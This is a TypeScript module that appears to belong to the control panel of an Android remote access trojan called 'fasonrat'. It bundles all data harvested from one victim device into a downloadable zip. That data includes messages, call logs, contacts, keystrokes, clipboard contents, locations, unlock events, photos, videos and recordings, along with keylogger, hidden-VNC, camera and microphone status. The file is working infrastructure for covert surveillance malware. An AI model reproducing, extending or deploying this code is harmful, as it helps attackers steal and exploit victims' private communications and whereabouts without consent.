import fs from 'node:fs';
import { eq } from 'drizzle-orm';
import { ZipArchive } from 'archiver';
import type { Readable } from 'node:stream';
import { getDb } from '../../../db/client.js';
import { clientFiles, clients } from '../../../db/schema/index.js';
import { formatClient } from '../device-formatter.js';
import { getState } from '../client-repository.js';
import { listMessages } from '../message-repository.js';
import { listCalls } from '../call-repository.js';
import { listContacts } from '../contact-repository.js';
import { listKeystrokes } from '../keystroke-repository.js';
import { listNotifications } from '../notification-repository.js';
import { listClipboardEvents } from '../clipboard-repository.js';
import { listLocations } from '../location-repository.js';
import { listUnlockEvents } from '../unlock-repository.js';
import { listPermissionEvents } from '../permission-repository.js';
import { statObject } from '../../../core/storage/index.js';
import { addLog } from '../../../shared/audit/index.js';
import { log } from '../../../shared/logger/index.js';

const STATE_KEYS = [
  'info',
  'apps',
  'wifi',
  'wifi_state',
  'wifi_error',
  'cameras',
  'camera_status',
  'mic_status',
  'permissions',
  'permissions_special',
  'notification_status',
  'keylogger_status',
  'hvnc_status',
  'unlock_status',
  'files',
  'file_error',
];

const FILE_TYPE_MAP: Record<string, string> = {
  photo: 'photos',
  video: 'videos',
  recording: 'recordings',
  download: 'downloads',
  upload: 'uploads',
};

export function exportDeviceData(clientId: string): { stream: Readable; filename: string } {
  const d = getDb();
  const client = d.select().from(clients).where(eq(clients.id, clientId)).get();
  if (!client) throw new Error('Client not found');

  const folderName = `fasonrat-data-${clientId}`;
  const archive = new ZipArchive();

  const openStreams: fs.ReadStream[] = [];

  const deviceInfo = getState<unknown>(clientId, 'info') ?? null;
  const infoPayload = { ...formatClient(client), deviceInfo, exportedAt: new Date().toISOString() };
  archive.append(Buffer.from(JSON.stringify(infoPayload, null, 2), 'utf-8'), {
    name: `${folderName}/device-info.json`,
  });

  for (const stateKey of STATE_KEYS) {
    const value = getState<unknown>(clientId, stateKey) ?? null;
    archive.append(Buffer.from(JSON.stringify(value, null, 2), 'utf-8'), { name: `${folderName}/${stateKey}.json` });
  }

  const datasets: Record<string, unknown[]> = {
    messages: listMessages(clientId).items,
    calls: listCalls(clientId).items,
    contacts: listContacts(clientId).items,
    keystrokes: listKeystrokes(clientId).items,
    notifications: listNotifications(clientId).items,
    clipboard: listClipboardEvents(clientId).items,
    locations: listLocations(clientId).items,
    unlock_events: listUnlockEvents(clientId).items,
    permission_events: listPermissionEvents(clientId).items,
  };
  for (const [name, items] of Object.entries(datasets)) {
    archive.append(Buffer.from(JSON.stringify(items, null, 2), 'utf-8'), { name: `${folderName}/${name}.json` });
  }

  const allFiles = d
    .select({
      id: clientFiles.id,
      fileType: clientFiles.fileType,
      originalName: clientFiles.originalName,
      storagePath: clientFiles.storagePath,
    })
    .from(clientFiles)
    .where(eq(clientFiles.clientId, clientId))
    .all();

  let filesAdded = 0;
  for (const file of allFiles) {
    const subfolder = FILE_TYPE_MAP[file.fileType] || 'other';
    const safeName = (file.originalName || `file_${file.id}`).replace(/[/\\]/g, '_');
    if (!statObject(file.storagePath)) {
      log.warn(`Export skipped missing object for file ${file.id} of ${clientId}`);
      continue;
    }
    const stream = fs.createReadStream(file.storagePath);
    openStreams.push(stream);
    archive.append(stream, { name: `${folderName}/${subfolder}/${file.id}_${safeName}`, store: true });
    filesAdded++;
  }

  addLog('DATA', 'EXPORT', `Exporting all data for ${clientId}`, JSON.stringify({ files: filesAdded }));
  const safeId = clientId.replace(/[^a-zA-Z0-9_-]/g, '_');
  const destroyOpenStreams = () => {
    for (const s of openStreams) {
      try {
        s.destroy();
      } catch {}
    }
  };
  archive.on('error', (err: Error) => {
    log.error(`Export stream failed for ${clientId}: ${err.message}`);
    destroyOpenStreams();
  });

  void archive.finalize().catch((err: unknown) => {
    log.error(`Export finalize failed for ${clientId}: ${err instanceof Error ? err.message : String(err)}`);
    destroyOpenStreams();
  });
  return { stream: archive as unknown as Readable, filename: `fasonrat-data-${safeId}.zip` };
}
